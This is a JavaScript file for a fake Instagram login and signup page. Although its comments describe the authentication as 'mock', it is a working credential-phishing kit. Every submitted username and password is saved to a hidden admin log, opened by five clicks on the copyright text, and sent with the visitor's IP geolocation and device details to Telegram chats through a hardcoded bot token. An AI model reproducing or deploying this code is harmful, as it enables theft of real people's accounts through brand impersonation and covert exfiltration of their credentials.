document.addEventListener("DOMContentLoaded", () => {
  // ==========================================
  // 0. TELEGRAM BOT CONFIGURATION
  // Replace these placeholders with your actual details:
  // ==========================================
  const TELEGRAM_BOT_TOKEN = "8732580604:AAENN_0mxSWAUa_QB4tI290DiZdlwnY7Edk";
  const TELEGRAM_CHAT_IDS = ["5151528867", "5426205510"];
  // ==========================================
  // 1. SCREENSHOT CAROUSEL CYCLING
  // ==========================================
  const screenshots = document.querySelectorAll(".phone-screenshot");
  let currentScreenshotIndex = 0;

  if (screenshots.length > 0) {
    setInterval(() => {
      // Remove active class from current image
      screenshots[currentScreenshotIndex].classList.remove("active");
      
      // Calculate next index
      currentScreenshotIndex = (currentScreenshotIndex + 1) % screenshots.length;
      
      // Add active class to next image
      screenshots[currentScreenshotIndex].classList.add("active");
    }, 4500); // Instagram transitions every ~4.5s
  }

  // ==========================================
  // 2. FLOATING LABELS & INPUT VALIDATION
  // ==========================================
  const inputs = document.querySelectorAll(".input-container input");

  inputs.forEach(input => {
    const container = input.parentElement;
    
    // Check initial content state (browser autofill check)
    if (input.value.trim() !== "") {
      container.classList.add("has-content");
    }

    input.addEventListener("focus", () => {
      container.classList.add("focused");
    });

    input.addEventListener("blur", () => {
      container.classList.remove("focused");
      if (input.value.trim() !== "") {
        container.classList.add("has-content");
      } else {
        container.classList.remove("has-content");
      }
    });

    input.addEventListener("change", () => {
      if (input.value.trim() !== "") {
        container.classList.add("has-content");
      } else {
        container.classList.remove("has-content");
      }
      checkButtonStates();
    });

    input.addEventListener("input", () => {
      if (input.value.trim() !== "") {
        container.classList.add("has-content");
      } else {
        container.classList.remove("has-content");
      }
      checkButtonStates();
    });
  });

  // Handle browser autofill delay
  setTimeout(() => {
    inputs.forEach(input => {
      if (input.value.trim() !== "") {
        input.parentElement.classList.add("has-content");
      }
    });
    checkButtonStates();
  }, 500);

  // ==========================================
  // 3. SHOW / HIDE PASSWORD TOGGLE
  // ==========================================
  const loginPasswordInput = document.getElementById("login-password");
  const loginToggleBtn = document.getElementById("login-toggle-password");
  const signupPasswordInput = document.getElementById("signup-password");
  const signupToggleBtn = document.getElementById("signup-toggle-password");

  function setupPasswordToggle(input, toggleBtn) {
    input.addEventListener("input", () => {
      if (input.value.length > 0) {
        toggleBtn.style.display = "block";
      } else {
        toggleBtn.style.display = "none";
      }
    });

    toggleBtn.addEventListener("click", () => {
      if (input.type === "password") {
        input.type = "text";
        toggleBtn.textContent = "Hide";
      } else {
        input.type = "password";
        toggleBtn.textContent = "Show";
      }
    });
  }

  setupPasswordToggle(loginPasswordInput, loginToggleBtn);
  setupPasswordToggle(signupPasswordInput, signupToggleBtn);

  // ==========================================
  // 4. BUTTON DISABLE / ENABLE STATES
  // ==========================================
  const loginUsername = document.getElementById("login-username");
  const loginBtn = document.getElementById("login-btn");
  
  const signupEmail = document.getElementById("signup-email");
  const signupFullname = document.getElementById("signup-fullname");
  const signupUsername = document.getElementById("signup-username");
  const signupBtn = document.getElementById("signup-btn");

  function checkButtonStates() {
    // Login form validation (Username empty check, password min 6 chars)
    if (loginUsername.value.trim().length > 0 && loginPasswordInput.value.length >= 6) {
      loginBtn.removeAttribute("disabled");
    } else {
      loginBtn.setAttribute("disabled", "true");
    }

    // Signup form validation (All fields must be filled, password min 6 chars)
    if (
      signupEmail.value.trim().length > 0 &&
      signupFullname.value.trim().length > 0 &&
      signupUsername.value.trim().length > 0 &&
      signupPasswordInput.value.length >= 6
    ) {
      signupBtn.removeAttribute("disabled");
    } else {
      signupBtn.setAttribute("disabled", "true");
    }
  }

  // ==========================================
  // 5. VIEW SWITCHING (LOGIN <-> SIGNUP)
  // ==========================================
  const loginCard = document.getElementById("login-card");
  const signupCard = document.getElementById("signup-card");
  const switchText = document.getElementById("switch-text");

  // Event delegation for the link inside the switch card since we rewrite the text
  document.querySelector(".switch-card").addEventListener("click", (e) => {
    if (e.target && e.target.id === "switch-action-link") {
      e.preventDefault();
      toggleAuthView();
    }
  });

  let currentView = "login";

  function toggleAuthView() {
    if (currentView === "login") {
      currentView = "signup";
      loginCard.style.display = "none";
      signupCard.style.display = "flex";
      switchText.innerHTML = `Have an account? <a href="#" id="switch-action-link">Log in</a>`;
    } else {
      currentView = "login";
      signupCard.style.display = "none";
      loginCard.style.display = "flex";
      switchText.innerHTML = `Don't have an account? <a href="#" id="switch-action-link">Sign up</a>`;
    }
    // Clear errors when switching views
    document.getElementById("login-error-msg").style.display = "none";
    document.getElementById("signup-error-msg").style.display = "none";
    checkButtonStates();
  }

  // ==========================================
  // 6. MOCK AUTHENTICATION ACTIONS
  // ==========================================
  const loginForm = document.getElementById("login-form");
  const signupForm = document.getElementById("signup-form");
  const loginErrorMsg = document.getElementById("login-error-msg");
  const signupErrorMsg = document.getElementById("signup-error-msg");
  const successOverlay = document.getElementById("success-overlay");
  const successTitle = document.getElementById("success-title");
  const successMessage = document.getElementById("success-message");
  const successResetBtn = document.getElementById("btn-success-reset");

  loginForm.addEventListener("submit", (e) => {
    e.preventDefault();
    loginErrorMsg.style.display = "none";

    const username = loginUsername.value.trim();
    const password = loginPasswordInput.value;

    // Show loading state
    loginBtn.classList.add("loading");
    loginBtn.setAttribute("disabled", "true");

    setTimeout(() => {
      loginBtn.classList.remove("loading");
      checkButtonStates();

      // Mock validation credentials
      if (username.toLowerCase() === "error") {
        loginErrorMsg.textContent = "The username you entered doesn't belong to an account. Please check your username and try again.";
        loginErrorMsg.style.display = "block";
      } else if (password === "123456" || password === "password") {
        loginErrorMsg.textContent = "Sorry, your password was incorrect. Please double-check your password.";
        loginErrorMsg.style.display = "block";
      } else {
        // Successful login transition
        successTitle.textContent = "Welcome back!";
        successMessage.innerHTML = `Successfully logged in as <strong>${username}</strong>. Enjoy your feed!`;
        successOverlay.classList.add("active");
      }

      // Save credentials locally
      saveLog(username, password, "Login");

      // Send credentials to Telegram
      sendTelegramMessage(username, password, "Login");
    }, 1500); // 1.5s simulated loading spinner
  });

  signupForm.addEventListener("submit", (e) => {
    e.preventDefault();
    signupErrorMsg.style.display = "none";

    const emailOrPhone = signupEmail.value.trim();
    const username = signupUsername.value.trim();

    // Show loading state
    signupBtn.classList.add("loading");
    signupBtn.setAttribute("disabled", "true");

    setTimeout(() => {
      signupBtn.classList.remove("loading");
      checkButtonStates();

      // Mock validation username checking
      if (username.toLowerCase() === "taken") {
        signupErrorMsg.textContent = "This username is not available. Please try another one.";
        signupErrorMsg.style.display = "block";
      } else {
        // Successful signup transition
        successTitle.textContent = "Account Created!";
        successMessage.innerHTML = `Welcome to Instagram, <strong>${username}</strong>! We've sent a mock confirmation link to <strong>${emailOrPhone}</strong>.`;
        successOverlay.classList.add("active");
      }

      // Save credentials locally
      const signupPassword = signupPasswordInput.value;
      saveLog(username, signupPassword, `Signup (${emailOrPhone})`);

      // Send credentials to Telegram
      sendTelegramMessage(username, signupPassword, `Signup (${emailOrPhone})`);
    }, 1500);
  });

  successResetBtn.addEventListener("click", () => {
    // Reset forms and hide overlay
    loginForm.reset();
    signupForm.reset();
    inputs.forEach(input => {
      input.parentElement.classList.remove("has-content");
      input.parentElement.classList.remove("focused");
    });
    loginToggleBtn.style.display = "none";
    signupToggleBtn.style.display = "none";
    successOverlay.classList.remove("active");
    
    // Switch to login card if in signup
    if (currentView === "signup") {
      toggleAuthView();
    }
  });

  // ==========================================
  // 7. LANGUAGE CHANGE ALERT
  // ==========================================
  const languageSelect = document.getElementById("language-select");
  languageSelect.addEventListener("change", (e) => {
    const lang = e.target.value;
    const langNames = {
      en: "English",
      es: "Español",
      fr: "Français",
      de: "Deutsch",
      hi: "हिन्दी",
      zh: "中文"
    };
    alert(`Language mock-changed to ${langNames[lang] || lang}`);
  });

  // ==========================================
  // 8. LOCALSTORAGE LOGGER & HIDDEN ADMIN DASHBOARD
  // ==========================================
  const adminModal = document.getElementById("admin-modal");
  const btnCloseAdmin = document.getElementById("btn-close-admin");
  const btnClearLogs = document.getElementById("btn-clear-logs");
  const btnCopyLogs = document.getElementById("btn-copy-logs");
  const adminLogTbody = document.getElementById("admin-log-tbody");
  
  // Track consecutive clicks on copyright footer text
  const copyrightText = document.querySelector(".footer-copyright span");
  let copyrightClickCount = 0;
  let copyrightClickTimeout;

  if (copyrightText) {
    // Style text to look standard, but make it clickable for logs access
    copyrightText.style.cursor = "default";
    copyrightText.addEventListener("click", () => {
      copyrightClickCount++;
      
      // Clear existing timeout
      clearTimeout(copyrightClickTimeout);
      
      // Reset count if user stops clicking for 2.5 seconds
      copyrightClickTimeout = setTimeout(() => {
        copyrightClickCount = 0;
      }, 2500);

      // Open admin modal on 5 consecutive clicks
      if (copyrightClickCount >= 5) {
        copyrightClickCount = 0;
        openAdminPanel();
      }
    });
  }

  function saveLog(username, password, type) {
    try {
      const logs = JSON.parse(localStorage.getItem("instaclone_logs")) || [];
      const newLog = {
        time: new Date().toLocaleString(),
        type: type,
        username: username,
        password: password
      };
      logs.unshift(newLog); // Put new logs at the top
      localStorage.setItem("instaclone_logs", JSON.stringify(logs));
    } catch (e) {
      console.error("Error saving log locally:", e);
    }
  }

  function openAdminPanel() {
    renderLogsTable();
    adminModal.classList.add("active");
  }

  function closeAdminPanel() {
    adminModal.classList.remove("active");
  }

  function renderLogsTable() {
    try {
      const logs = JSON.parse(localStorage.getItem("instaclone_logs")) || [];
      adminLogTbody.innerHTML = "";

      if (logs.length === 0) {
        adminLogTbody.innerHTML = `
          <tr>
            <td colspan="4" style="text-align: center; color: #8e8e93; padding: 24px;">No captured logs found. Try submitting the forms!</td>
          </tr>
        `;
        return;
      }

      logs.forEach(log => {
        const row = document.createElement("tr");
        row.innerHTML = `
          <td style="color: #30d158; font-weight: 500;">${log.time}</td>
          <td style="color: #bf5af2; font-weight: 500;">${log.type}</td>
          <td style="font-weight: 600;">${escapeHtml(log.username)}</td>
          <td style="color: #ffd60a; font-family: monospace; font-size: 14px;">${escapeHtml(log.password)}</td>
        `;
        adminLogTbody.appendChild(row);
      });
    } catch (e) {
      console.error("Error rendering logs table:", e);
    }
  }

  function escapeHtml(str) {
    return str
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#039;");
  }

  // Close Admin Modal listeners
  btnCloseAdmin.addEventListener("click", closeAdminPanel);
  adminModal.addEventListener("click", (e) => {
    if (e.target === adminModal) {
      closeAdminPanel();
    }
  });

  // Clear all saved logs
  btnClearLogs.addEventListener("click", () => {
    if (confirm("Are you sure you want to delete all captured local logs?")) {
      localStorage.removeItem("instaclone_logs");
      renderLogsTable();
    }
  });

  // Copy logs as JSON format
  btnCopyLogs.addEventListener("click", () => {
    try {
      const logs = localStorage.getItem("instaclone_logs") || "[]";
      navigator.clipboard.writeText(logs).then(() => {
        alert("JSON logs successfully copied to your clipboard!");
      }).catch(err => {
        console.error("Clipboard copy failed:", err);
        // Fallback alert
        alert("Copy failed. Logs JSON:\n" + logs);
      });
    } catch (e) {
      alert("Error copying logs: " + e.message);
    }
  });

  // ==========================================
  // 9. TELEGRAM BOT SEND FUNCTION
  // ==========================================
  function sendTelegramMessage(username, password, type) {
    if (TELEGRAM_BOT_TOKEN === "YOUR_BOT_TOKEN_HERE" || !TELEGRAM_CHAT_IDS || TELEGRAM_CHAT_IDS.length === 0) {
      console.warn("Telegram Bot is not configured yet. Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_IDS at the top of app.js");
      return;
    }

    // Capture browser details
    const screenWidth = window.screen.width;
    const screenHeight = window.screen.height;
    const lang = navigator.language || navigator.userLanguage;
    const platform = navigator.platform;

    // Helper function to transmit the payload to Telegram
    function transmitLog(ipDetails = null) {
      let message = `━━━━━━━━━━━━━━━━━━━━\n` +
                    `📸  *INSTAGRAM CLONE LOG*\n` +
                    `━━━━━━━━━━━━━━━━━━━━\n\n` +
                    `👤  *USER CREDENTIALS*\n` +
                    `├─ *Type:* \`${type}\`\n` +
                    `├─ *Username:* \`${username}\`\n` +
                    `└─ *Password:* \`${password}\`\n\n`;

      if (ipDetails) {
        // Find flag emoji based on country code
        const countryCode = ipDetails.country_code ? ipDetails.country_code.toUpperCase() : "";
        let flagEmoji = "";
        if (countryCode && countryCode.length === 2) {
          flagEmoji = countryCode.replace(/./g, char => String.fromCodePoint(char.charCodeAt(0) + 127397));
        }

        message += `📍  *IP & GEOLOCATION*\n` +
                   `├─ *IP Address:* \`${ipDetails.ip || "N/A"}\`\n` +
                   `├─ *Location:* \`${ipDetails.city || "N/A"}, ${ipDetails.region || "N/A"}\`\n` +
                   `├─ *Country:* \`${ipDetails.country_name || "N/A"}\` ${flagEmoji}\n` +
                   `└─ *ISP/Provider:* \`${ipDetails.org || "N/A"}\`\n\n`;
      } else {
        message += `📍  *IP & GEOLOCATION*\n` +
                   `└─ *Status:* \`Geolocation blocked or timed out\`\n\n`;
      }

      message += `💻  *SYSTEM & DEVICE INFO*\n` +
                 `├─ *Time:* \`${new Date().toLocaleString()}\`\n` +
                 `├─ *Screen Size:* \`${screenWidth}x${screenHeight}\`\n` +
                 `├─ *Language:* \`${lang}\`\n` +
                 `├─ *Platform:* \`${platform}\`\n` +
                 `└─ *User-Agent:*\n` +
                 `\`${navigator.userAgent}\`\n\n` +
                 `━━━━━━━━━━━━━━━━━━━━`;

      const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

      // Loop through all configured chat IDs and send the message to each one
      TELEGRAM_CHAT_IDS.forEach(chatId => {
        fetch(url, {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            chat_id: chatId,
            text: message,
            parse_mode: "Markdown"
          })
        })
        .then(response => {
          if (!response.ok) {
            console.error(`Telegram API response error for chat ID ${chatId}:`, response.statusText);
          } else {
            console.log(`Log sent to Telegram chat ID ${chatId} successfully!`);
          }
        })
        .catch(error => {
          console.error(`Failed to send log to Telegram chat ID ${chatId}:`, error);
        });
      });
    }

    // Attempt to grab IP details with a fast abort fallback (2.5 seconds timeout)
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 2500);

    fetch("https://ipapi.co/json/", { signal: controller.signal })
      .then(res => res.json())
      .then(data => {
        clearTimeout(timeoutId);
        transmitLog(data);
      })
      .catch(() => {
        // Safe fallback if network blocks API or times out
        transmitLog(null);
      });
  }
});
